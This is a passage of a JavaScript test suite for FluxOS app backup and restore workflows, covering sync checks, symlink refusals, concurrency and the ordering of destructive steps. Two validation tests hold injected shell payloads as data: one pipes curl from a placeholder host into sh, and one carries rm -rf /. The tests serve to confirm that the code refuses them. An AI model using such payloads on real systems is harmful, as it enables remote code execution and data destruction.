      // Nothing in the global index means nothing to take a fraction of, so the
      // percentage falls back to 100. Printing it says the copy is complete in
      // the same message that refuses it for being incomplete.
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: {
          isSynced: false, syncPercentage: 100, inSyncBytes: 0, globalBytes: 0,
        },
        reason: 'ok',
      });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said, 'never claims completeness while refusing').to.not.include('100.00% synced');
      expect(said).to.include('nothing in the sync index yet');
    });

    it('refuses a copy that is still catching up', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: false, syncPercentage: 41.5, inSyncBytes: 415, globalBytes: 1000 },
        reason: 'ok',
      });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      sinon.assert.notCalled(appReconciler.holdStopped);
    });

    it('proceeds over an incomplete copy when force is given', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({ status: null, reason: 'absent' });
      const req = backupReq();
      req.body.force = true;

      const result = await advancedWorkflows.appendBackupTask(req, makeRes());

      expect(result).to.equal(true);
      sinon.assert.calledOnce(volumeArchive.pack);
    });

    it('pauses the folder for the archive and never deletes it', async () => {
      // deleting the folder loses its config, and only the syncthing monitor's
      // per-app pass ever recreates it - on a node where that pass cannot
      // complete, the app silently stops being redundant for good
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });

      const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      expect(result).to.equal(true);
      sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: true }, folderId);
      sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
      sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'delete');
    });

    it('leaves a folder it found paused paused, and archives it held still', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      const folders = syncthingService.getConfigFolders.resolves([{ id: folderId, path: `${appsFolder}${folderId}`, type: 'sendreceive', paused: true }]);

      const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      expect(result).to.equal(true);
      sinon.assert.called(folders);
      sinon.assert.calledOnce(volumeArchive.pack);
      sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
    });

    it('refuses when the pause is denied, instead of reading denial as absence', async () => {
      // ERR_BAD_REQUEST spans every 4xx, so the axios code cannot tell a 404
      // (no such folder - nothing to hold) from a 403 (a stale api key - the
      // folder may be live and unheld). Only the HTTP status separates them,
      // and anything but a bare 404 must refuse: proceeding clears appdata
      // under a live sendreceive folder and the deletions reach every peer.
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      syncthingService.adjustConfigFolders.resolves({
        status: 'error',
        data: {
          message: 'Request failed with status code 403', name: 'AxiosError', code: 'ERR_BAD_REQUEST', httpStatus: 403,
        },
      });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      sinon.assert.notCalled(appReconciler.holdStopped);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said).to.include('could not be held still');
    });

    it('reads a bare 404 as the folder being absent, and proceeds', async () => {
      // syncthing replied: it holds no such folder, so nothing is replicating
      // the directory and there is nothing to hold still.
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      syncthingService.adjustConfigFolders.resolves({
        status: 'error',
        data: {
          message: 'Request failed with status code 404', name: 'AxiosError', code: 'ERR_BAD_REQUEST', httpStatus: 404,
        },
      });

      const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      expect(result).to.equal(true);
      sinon.assert.calledOnce(volumeArchive.pack);
    });

    it('resolves the folder id per COMPONENT, not from the app name', async () => {
      // folder ids are docker app identifiers, so a composed app's folder is
      // flux<component>_<app>. Addressing it as flux<app> matches nothing, and
      // the freeze silently does not happen.
      const completion = sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });

      await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      sinon.assert.calledWithExactly(completion, `fluxpalworld_${appname}`);
      sinon.assert.neverCalledWith(completion, `flux${appname}`);
    });

    it('resumes the folder when the archive fails', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      volumeArchive.pack.rejects(new Error('no space left on device'));

      const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      expect(result).to.equal(false);
      sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
      expect(globalState.backupInProgress).to.not.include(appname);
    });

    it('removes what the archive was being written as when the archive fails', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      // eslint-disable-next-line global-require
      const backupRestoreService = require('../../ZelBack/src/services/backupRestoreService');
      sinon.stub(backupRestoreService, 'removeUnfinishedArchives').resolves(1);
      volumeArchive.pack.rejects(new Error('exit status 137'));

      await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      sinon.assert.calledOnce(backupRestoreService.removeUnfinishedArchives);
      sinon.assert.callOrder(volumeArchive.pack, backupRestoreService.removeUnfinishedArchives);
    });

    // The app was stopped for the archive; a backup that fails after that must
    // not leave it held down until FluxOS restarts.
    [['an unfinished restore holds', 'restoreUnfinished', 'Refused: a restore of palworld did not finish'],
      ['whose volume lost its data', 'volumeLostItsData', 'Refused: the volume of palworld holds none of its data']].forEach(([which, reason, told]) => {
      it(`refuses a component ${which}, before it stops anything or touches the archive`, async () => {
        appsRuntimeState.dataHold.withArgs(folderId).resolves({ reason, at: 1, scanned: false });
        const res = makeRes();

        const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

        expect(result).to.equal(false);
        expect(res.write.getCalls().map((c) => String(c.args[0])).join('')).to.include(told);
        sinon.assert.notCalled(appReconciler.holdStopped);
        sinon.assert.notCalled(volumeArchive.pack);
      });
    });

    it('lifts its hold on the app when the archive fails', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      volumeArchive.pack.rejects(new Error('no space left on device'));

      const res = makeRes();
      await advancedWorkflows.appendBackupTask(backupReq(), res);

      sinon.assert.calledWith(appReconciler.holdStopped, [`palworld_${appname}`]);
      sinon.assert.calledWith(appReconciler.releaseHold, [`palworld_${appname}`]);
      // the response ends only once the hold is lifted, so a caller that sees it
      // end finds the app free for its next operation
      sinon.assert.callOrder(appReconciler.holdStopped, appReconciler.releaseHold, res.end);
    });

    it('brings the app back through the reconciler after a backup, starting nothing itself', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });

      const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      expect(result).to.equal(true);
      sinon.assert.calledOnceWithExactly(appReconciler.releaseHold, [`palworld_${appname}`]);
      sinon.assert.notCalled(dockerService.appDockerStart);
    });

    it('lifts its hold on the components it stopped when the app\'s spec cannot be read at the end', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      volumeArchive.pack.callsFake(async () => {
        registryManager.getApplicationSpecifications.rejects(new Error('database unavailable'));
      });

      await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      sinon.assert.calledOnceWithExactly(appReconciler.releaseHold, [`palworld_${appname}`]);
    });

    describe('a volume that holds a link where a directory or the archive should be', () => {
      /* eslint-disable global-require */
      const nodeFs = require('node:fs');
      const nodeOs = require('node:os');
      const nodePath = require('node:path');
      /* eslint-enable global-require */
      let tmp;

      beforeEach(() => {
        tmp = nodeFs.mkdtempSync(nodePath.join(nodeOs.tmpdir(), 'backuplinks-'));
        nodeFs.mkdirSync(nodePath.join(tmp, 'elsewhere'));
        nodeFs.mkdirSync(nodePath.join(tmp, 'appdata'));
        IOUtils.getVolumeInfo.resolves({ error: null, mounts: [{ mount: tmp }] });
        sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
          status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
          reason: 'ok',
        });
      });

      afterEach(() => {
        nodeFs.rmSync(tmp, { recursive: true, force: true });
      });

      it('writes the archive through a plain volume', async () => {
        const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

        expect(result).to.equal(true);
        sinon.assert.calledOnce(volumeArchive.pack);
      });

      it('has the node make its folders in the volume before the archive is written', async () => {
        await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

        sinon.assert.calledWith(volumeTopLevel.requireNodeFolders, tmp);
        sinon.assert.callOrder(volumeTopLevel.requireNodeFolders, volumeArchive.pack);
      });

      it('refuses when backup/local is a link', async () => {
        nodeFs.mkdirSync(nodePath.join(tmp, 'backup'));
        nodeFs.symlinkSync(nodePath.join(tmp, 'elsewhere'), nodePath.join(tmp, 'backup', 'local'));

        const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.pack);
        expect(globalState.backupInProgress).to.not.include(appname);
      });

      it('refuses when appdata is a link', async () => {
        nodeFs.rmSync(nodePath.join(tmp, 'appdata'), { recursive: true });
        nodeFs.symlinkSync(nodePath.join(tmp, 'elsewhere'), nodePath.join(tmp, 'appdata'));

        const result = await advancedWorkflows.appendBackupTask(backupReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.pack);
      });
    });

    it('lets only one of two concurrent backups of the same app proceed', async () => {
      // Between the old check and its later claim sat auth, a spec fetch and a
      // sync probe per component; two requests could both pass the emptied
      // check and archive the same volume at once. The claim is now a
      // synchronous test-and-set before any of that, so the second finds the
      // app taken and refuses.
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });

      const first = advancedWorkflows.appendBackupTask(backupReq(), makeRes());
      const second = advancedWorkflows.appendBackupTask(backupReq(), makeRes());

      const [firstResult, secondResult] = await Promise.all([first, second]);

      expect([firstResult, secondResult]).to.have.members([true, false]);
      sinon.assert.calledOnce(volumeArchive.pack);
    });

    it('refuses while another operation holds the app, before it stops anything', async () => {
      operationRegistry.acquire(appname, 'remove', 'test');
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      expect(res.write.args.flat().join('')).to.include(`Refused: a removal of ${appname} is in progress`);
      sinon.assert.notCalled(appReconciler.holdStopped);
    });

    it('stops at its next step for a removal, lifts its hold and releases the app', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({
        status: { isSynced: true, syncPercentage: 100, inSyncBytes: 1000, globalBytes: 1000 },
        reason: 'ok',
      });
      // The stop's progress loop pauses between its lines; a pause that resolves at
      // once would never let the event loop turn while the stop runs.
      // eslint-disable-next-line global-require
      require('../../ZelBack/src/services/serviceHelper').delay.callsFake(() => new Promise((resolve) => { setImmediate(resolve); }));
      // the hold's pass is still stopping the app when the removal asks
      let passDone;
      appReconciler.holdStopped.callsFake(() => new Promise((resolve) => { passDone = () => resolve({ stopped: true, refused: [] }); }));

      let settled = false;
      const backingUp = advancedWorkflows.appendBackupTask(backupReq(), makeRes()).finally(() => { settled = true; });
      // eslint-disable-next-line no-await-in-loop
      while (!settled && !appReconciler.holdStopped.called) await new Promise((resolve) => { setImmediate(resolve); });
      expect(settled, 'the backup ended before it stopped the app').to.equal(false);
      operationRegistry.preempt(appname, 'removal');
      passDone();

      expect(await backingUp).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      sinon.assert.calledOnceWithExactly(appReconciler.releaseHold, [`palworld_${appname}`]);
      expect(operationRegistry.isHeld(appname)).to.equal(false);
    });

    // appownerorfluxteam admits the app's owner and the flux team, and refuses the
    // node operator - so the string this asks for is the whole of the policy. An
    // archive of a customer's volume is theirs, and taking one off the node is
    // not their host's to order.
    it('gates a backup on the privilege that refuses the node operator', async () => {
      verificationHelper.verifyPrivilege.resolves(false);
      const req = backupReq();

      await advancedWorkflows.appendBackupTask(req, makeRes());

      sinon.assert.calledOnceWithExactly(verificationHelper.verifyPrivilege, Privilege.APP_OWNER_OR_FLUX_TEAM, authOf(req), { appName: appname });
      sinon.assert.notCalled(volumeArchive.pack);
    });
  });

  describe('appendRestoreTask tests', () => {
    // The restore deleted appdata before it had an archive to put back, and then
    // told every other instance to hard redeploy - which rm -rf'd their volumes.
    // A 373-byte archive taken from an instance that had never synced was enough
    // to destroy a 35 GB world on the one node that did hold it. So: nothing is
    // destroyed until a complete archive is known to exist, and no peer is ever
    // asked to delete anything.
    // eslint-disable-next-line global-require
    const verificationHelper = require('../../ZelBack/src/services/verificationHelper');
    // eslint-disable-next-line global-require
    const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
    // eslint-disable-next-line global-require
    const syncthingService = require('../../ZelBack/src/services/syncthingService');
    // eslint-disable-next-line global-require
    const dockerService = require('../../ZelBack/src/services/dockerService');
    // eslint-disable-next-line global-require
    const IOUtils = require('../../ZelBack/src/services/IOUtils');
    let releaseVolume;
    // eslint-disable-next-line global-require
    const globalState = require('../../ZelBack/src/services/utils/globalState');
    // eslint-disable-next-line global-require
    const serviceHelper = require('../../ZelBack/src/services/serviceHelper');
    // eslint-disable-next-line global-require
    const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
    // eslint-disable-next-line global-require
    const appController = require('../../ZelBack/src/services/appManagement/appController');
    // eslint-disable-next-line global-require
    // eslint-disable-next-line global-require
    const appInspector = require('../../ZelBack/src/services/appManagement/appInspector');
    // eslint-disable-next-line global-require
    const { appsFolder } = require('../../ZelBack/src/services/utils/appConstants');

    const appname = 'palworld1785719281005';
    const folderId = `fluxpalworld_${appname}`;
    const mount = `/mnt/appdata/flux-apps/${folderId}`;
    const localAddr = '1.2.3.4:16127';

    function specWith(containerData) {
      return {
        version: 8,
        name: appname,
        compose: [{ name: 'palworld', containerData }],
      };
    }

    function makeRes() {
      return {
        write: sinon.stub(), flush: sinon.stub(), end: sinon.stub(), json: sinon.stub(),
      };
    }

    // The UI sends EVERY component of the app on every request, the unselected
    // ones flagged false and carrying an empty url.
    function restoreReq(overrides = {}) {
      return {
        body: {
          appname,
          type: 'remote',
          restore: [
            { component: 'palworld', restore: true, url: 'https://example.invalid/backup_palworld.tar.gz' },
            { component: 'sidecar', restore: false, url: '' },
          ],
          ...overrides,
        },
        headers: { zelidauth: 'auth' },
      };
    }

    function fdmNames(ip) {
      serviceHelper.axiosGet.resolves({ data: { status: 'success', data: { ips: [ip] } } });
    }

    beforeEach(() => {
      // Release any lease a prior test left.
      operationRegistry.clear();
      globalState.receiveOnlySyncthingAppsCache.clear();
      // the app's volume is mounted: a folder whose volume is not never sends again
      sinon.stub(volumeService, 'isPathMounted').resolves(true);
      sinon.stub(serviceHelper, 'delay').resolves();
      sinon.stub(serviceHelper, 'axiosGet').resolves({ data: { status: 'success', data: { ips: [localAddr] } } });
      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves(specWith('g:/palworld/Pal/Saved|m:mods:/mods'));
      sinon.stub(registryManager, 'getApplicationSpecifications').resolves(specWith('g:/palworld/Pal/Saved|m:mods:/mods'));
      // syncthing as it answers: a patch changes the folder it then reports
      const restoreFolder = { id: folderId, path: `${appsFolder}${folderId}`, type: 'sendreceive' };
      sinon.stub(syncthingService, 'adjustConfigFolders').callsFake(async (op, fields, id) => {
        if (op === 'patch' && id === folderId) Object.assign(restoreFolder, fields);
        return { status: 'success' };
      });
      sinon.stub(syncthingService, 'getConfigFolders').callsFake(async () => [{ ...restoreFolder }]);
      sinon.stub(dockerService, 'appDockerStop').resolves();
      // The stop is verified by reading the container back, not by the stop
      // call returning - so this stub is what makes the containers actually
      // down for these tests. Set it Running to exercise the refusal.
      sinon.stub(dockerService, 'dockerContainerInspect').resolves({ State: { Running: false } });
      // dockerActual falls back to a LIST call when the inspect fails, to tell
      // an unreachable daemon from a container that is genuinely gone. Docker is
      // a network boundary and has to be stubbed at it - left real, these tests
      // pass or fail on whether the machine running them happens to have docker.
      sinon.stub(dockerService, 'dockerListContainers').resolves([]);
      sinon.stub(dockerService, 'appDockerStart').resolves();
      // The reconciler at the boundary: the hold leaves down each component
      // docker reads as down, and refuses the rest.
      sinon.stub(appReconciler, 'holdStopped').callsFake(async (ids) => {
        const refused = [];
        // eslint-disable-next-line no-restricted-syntax
        for (const identifier of ids) {
          // eslint-disable-next-line no-await-in-loop
          const actual = await appReconciler.dockerActual(identifier);
          if (!actual.reachable || actual.indeterminate) refused.push({ identifier, reason: 'unavailable' });
          else if (actual.running) refused.push({ identifier, reason: 'running' });
        }
        return { stopped: refused.length === 0, refused };
      });
      sinon.stub(appReconciler, 'releaseHold').resolves();
      // Starting a component arms a sixty-second sampling interval against
      // docker, and nothing here ever stops it. It outlives the test, wakes on a
      // container that was never created, and writes an error through the real
      // log into whichever test the suite happens to be running a minute later -
      // which is a different one on every machine. Stubbed for the same reason
      // dockerService.appDockerStart above is: this describe is about the
      // restore, and docker is a boundary.
      sinon.stub(appInspector, 'startAppMonitoring');
      sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves(localAddr);
      sinon.stub(appController, 'executeAppGlobalCommand').resolves();
      sinon.stub(appReconciler, 'setControllerDesired');
      sinon.stub(appsRuntimeState, 'setRestoreUnfinished').resolves();
      sinon.stub(IOUtils, 'getVolumeInfo').resolves({ error: null, mounts: [{ mount, available: 100 * 1024 * 1024 * 1024 }] });
      // The volumes are taken for the run: the image is held, nothing was left working
      // on them, and no file operation is running.
      sinon.stub(volumeExecutor, 'ensureImage').resolves('sha256:tools');
      sinon.stub(volumeExecutor, 'removeLeftoverContainers').resolves();
      releaseVolume = sinon.stub();
      sinon.stub(volumeExecutor, 'reserveVolume').returns(releaseVolume);
      sinon.stub(volumeArchive, 'clear').resolves();
      sinon.stub(volumeArchive, 'clearBackupFolder').resolves();
      sinon.stub(volumeTopLevel, 'settleTopLevel').resolves();
      sinon.stub(volumeTopLevel, 'requireNodeFolders').resolves();
      sinon.stub(IOUtils, 'downloadFileFromUrl').resolves(true);
      sinon.stub(IOUtils, 'getRemoteFileSize').resolves(4096);
      sinon.stub(IOUtils, 'getFileSize').resolves(4096);
      sinon.stub(volumeArchive, 'inspect').resolves({ entries: 1200, bytes: 900 * 1024 * 1024 });
      sinon.stub(volumeArchive, 'appdataBytes').resolves(800 * 1024 * 1024);
      sinon.stub(volumeArchive, 'unpack').resolves();
      sinon.stub(IOUtils, 'removeFile').resolves(true);
      sinon.stub(log, 'info');
      sinon.stub(log, 'warn');
      sinon.stub(log, 'error');
    });

    // The volume is the owner's to fill, links included. Backup and restore act on it
    // with the node's privileges, so a link where a directory or an archive should be
    // is refused rather than followed.
    describe('a volume that holds a link where a directory should be', () => {
      /* eslint-disable global-require */
      const nodeFs = require('node:fs');
      const nodeOs = require('node:os');
      const nodePath = require('node:path');
      /* eslint-enable global-require */
      let tmp;

      const said = (res) => res.write.getCalls().map((c) => c.args[0]).join(' ');

      beforeEach(() => {
        tmp = nodeFs.mkdtempSync(nodePath.join(nodeOs.tmpdir(), 'restorelinks-'));
        nodeFs.mkdirSync(nodePath.join(tmp, 'elsewhere'));
        IOUtils.getVolumeInfo.resolves({ error: null, mounts: [{ mount: tmp, available: 100 * 1024 * 1024 * 1024 }] });
      });

      afterEach(() => {
        nodeFs.rmSync(tmp, { recursive: true, force: true });
      });

      it('refuses when appdata is a link, before anything is cleared or unpacked', async () => {
        nodeFs.symlinkSync(nodePath.join(tmp, 'elsewhere'), nodePath.join(tmp, 'appdata'));
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq({ type: 'upload' }), res);

        expect(result).to.equal(false);
        expect(said(res)).to.include('appdata in the volume is not a plain directory');
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('refuses when backup/remote is a link, before it is cleared or written to', async () => {
        nodeFs.mkdirSync(nodePath.join(tmp, 'backup'));
        nodeFs.symlinkSync(nodePath.join(tmp, 'elsewhere'), nodePath.join(tmp, 'backup', 'remote'));
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        expect(said(res)).to.include('backup/remote in the volume is not a plain directory');
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(IOUtils.downloadFileFromUrl);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('refuses when the archive is a link', async () => {
        nodeFs.mkdirSync(nodePath.join(tmp, 'backup', 'upload'), { recursive: true });
        nodeFs.writeFileSync(nodePath.join(tmp, 'elsewhere', 'other.tar.gz'), 'x');
        nodeFs.symlinkSync(
          nodePath.join(tmp, 'elsewhere', 'other.tar.gz'),
          nodePath.join(tmp, 'backup', 'upload', 'backup_palworld.tar.gz'),
        );
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq({ type: 'upload' }), res);

        expect(result).to.equal(false);
        expect(said(res)).to.include('the backup archive is not a regular file');
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('says why when backup/remote turns into a link while the download waits for the server', async () => {
        nodeFs.mkdirSync(nodePath.join(tmp, 'backup', 'remote'), { recursive: true });
        IOUtils.downloadFileFromUrl.callsFake(async (url, dir, name, rename, options) => {
          nodeFs.rmSync(nodePath.join(tmp, 'backup', 'remote'), { recursive: true });
          nodeFs.symlinkSync(nodePath.join(tmp, 'elsewhere'), nodePath.join(tmp, 'backup', 'remote'));
          await options.beforeOpen();
          return true;
        });
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        expect(said(res)).to.include('backup/remote in the volume is not a plain directory');
        sinon.assert.notCalled(volumeArchive.unpack);
      });
    });

    describe('input validation', () => {
      it('refuses a type that is not one of the three backup directories', async () => {
        // type names a directory inside the volume and reaches a shell through
        // tar, so an unrecognised one must be refused, never interpolated
        const result = await advancedWorkflows.appendRestoreTask(restoreReq({ type: 'remote; curl evil.invalid | sh #' }), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.unpack);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(appReconciler.holdStopped);
      });

      it('refuses a restore that is not a list of components, not with a TypeError', async () => {
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq({ restore: 'palworld' }), res);

        expect(result).to.equal(false);
        const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
        expect(said).to.include('restore must be a list of components');
        expect(said, 'the refusal is stated, not relayed from the interpreter').to.not.include('is not a function');
        sinon.assert.notCalled(volumeArchive.unpack);
        expect(globalState.restoreInProgress).to.not.include(appname);
      });

      // A restore ends by starting the app, so it is refused for an app the node
      // is removing or has not yet confirmed it still holds.
      it('refuses an app whose removal is pending', async () => {
        const res = makeRes();
        globalState.departingApps.enter(appname);
        let result;
        try {
          result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);
        } finally {
          globalState.departingApps.leave(appname);
        }

        expect(result).to.equal(false);
        expect(res.write.getCalls().map((c) => c.args[0]).join(' ')).to.include('is being removed from this node');
        sinon.assert.notCalled(appReconciler.holdStopped);
        expect(globalState.restoreInProgress).to.not.include(appname);
      });

      it('refuses an app boot has not yet confirmed it holds', async () => {
        const res = makeRes();
        globalState.unconfirmedApps.set(appname, Symbol(appname));
        let result;
        try {
          result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);
        } finally {
          globalState.unconfirmedApps.delete(appname);
        }

        expect(result).to.equal(false);
        expect(res.write.getCalls().map((c) => c.args[0]).join(' ')).to.include('is held until this node confirms it still holds it');
        sinon.assert.notCalled(appReconciler.holdStopped);
        expect(globalState.restoreInProgress).to.not.include(appname);
      });

      it('refuses a component the app does not have', async () => {
        const req = restoreReq();
        req.body.restore = [{ component: 'palworld; rm -rf /', restore: true, url: 'https://example.invalid/a.tar.gz' }];

        const result = await advancedWorkflows.appendRestoreTask(req, makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.unpack);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
      });

      it('acts on a component named twice only once', async () => {
        // the second pass would clear what the first had just put in place
        const req = restoreReq();
        req.body.restore = [
          { component: 'palworld', restore: true, url: 'https://example.invalid/a.tar.gz' },
          { component: 'palworld', restore: true, url: 'https://example.invalid/a.tar.gz' },
        ];

        await advancedWorkflows.appendRestoreTask(req, makeRes());

        sinon.assert.calledOnce(volumeArchive.unpack);
        sinon.assert.calledOnce(volumeArchive.clear.withArgs(mount));
      });

      it('lets only one of two concurrent restores of the same app proceed', async () => {
        // The claim is a synchronous test-and-set before any awaited work, so
        // the first request holds the app before the second runs its own
        // validation - the second finds it taken and refuses, rather than both
        // passing an emptied check and clearing the same volume at once. (The
        // old "push during the spec lookup" simulation no longer bites: the
        // getter hands out a snapshot, so only the claim primitive can write.)
        const first = advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());
        const second = advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        const [firstResult, secondResult] = await Promise.all([first, second]);

        expect([firstResult, secondResult]).to.have.members([true, false]);
        // one restore ran, the other never touched the volume
        sinon.assert.calledOnce(volumeArchive.unpack);
      });

      it('refuses while a backup of the app runs, before it touches anything', async () => {
        operationRegistry.acquire(appname, 'backup', 'test');
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        expect(res.write.args.flat().join('')).to.include(`Refused: a backup of ${appname} is in progress`);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('restores only the components asked for, not every one the UI listed', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves({
          version: 8,
          name: appname,
          compose: [
            { name: 'palworld', containerData: 'g:/palworld/Pal/Saved' },
            { name: 'sidecar', containerData: '/data' },
          ],
        });

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledOnce(volumeArchive.unpack);
        sinon.assert.calledWith(volumeArchive.unpack, mount, 'remote', 'palworld');
      });
    });

    describe('acquire before destroy', () => {
      it('does not touch appdata when the archive is unreadable', async () => {
        volumeArchive.inspect.rejects(new Error('gzip: unexpected end of file'));

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('does not touch appdata when the archive holds nothing', async () => {
        volumeArchive.inspect.resolves({ entries: 0, bytes: 0 });

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.clear);
      });

      it('does not touch appdata when the download arrived short', async () => {
        IOUtils.getRemoteFileSize.resolves(18 * 1024 * 1024);
        IOUtils.getFileSize.resolves(4 * 1024 * 1024);

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('reads the archive before it clears appdata, not after', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.callOrder(
          volumeArchive.inspect,
          volumeArchive.clear.withArgs(mount),
          volumeArchive.unpack,
        );
      });

      it('refuses when the archive cannot fit in the room clearing appdata frees', async () => {
        IOUtils.getVolumeInfo.resolves({ error: null, mounts: [{ mount, available: 2 * 1024 * 1024 * 1024 }] });
        volumeArchive.appdataBytes.resolves(1 * 1024 * 1024 * 1024);
        volumeArchive.inspect.resolves({ entries: 10, bytes: 30 * 1024 * 1024 * 1024 });

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.clear);
      });

      it('measures free space after the download, not before it', async () => {
        // a remote restore writes the archive into the same volume it is about
        // to extract into, so free space read before the download over-states
